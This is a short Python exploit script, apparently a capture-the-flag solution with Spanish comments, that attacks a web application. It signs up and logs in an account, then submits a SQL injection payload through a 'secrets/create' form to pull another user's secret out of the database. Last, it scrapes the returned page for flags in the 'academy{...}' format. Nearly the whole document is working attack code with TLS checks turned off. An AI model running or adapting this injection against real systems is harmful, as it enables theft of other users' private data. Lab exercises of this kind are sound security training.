import re
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

URL = input("Ingresar la URL de la instancia: ").rstrip("/") + "/"
credenciales = {"username": "prueba", "password": "prueba"}
payload = {"content": "'|| (SELECT content FROM secrets WHERE owner_id = 'e2a66f7d-2ce6-4861-b4aa-be8e069601cb') ||'"}

signup = requests.post(url=URL+"signup", timeout=5, data=credenciales, verify=False)
if signup.status_code == 200:
    print("Cuenta registrada")

login = requests.post(url=URL+"login", timeout=5, data=credenciales, verify=False, allow_redirects=False)
cookie = login.cookies.get("auth_token")

if not cookie:
    raise SystemExit("Cuenta ya existente o login rechazado.")
print("Sesión iniciada")

headers = {"Cookie": f"auth_token={cookie}", "user-agent": "Mozilla/5.0"}

requests.post(url=URL + "secrets/create", headers=headers, timeout=5, data=payload, verify=False, allow_redirects=False)
respuesta = requests.get(url=URL, verify=False, timeout=5, headers=headers)

# El formato de la flag para PicoCTF es academy{flag}
flags = set(re.findall(r"academy\{[^}]+\}", respuesta.text))
for flag in flags:
    print(flag)
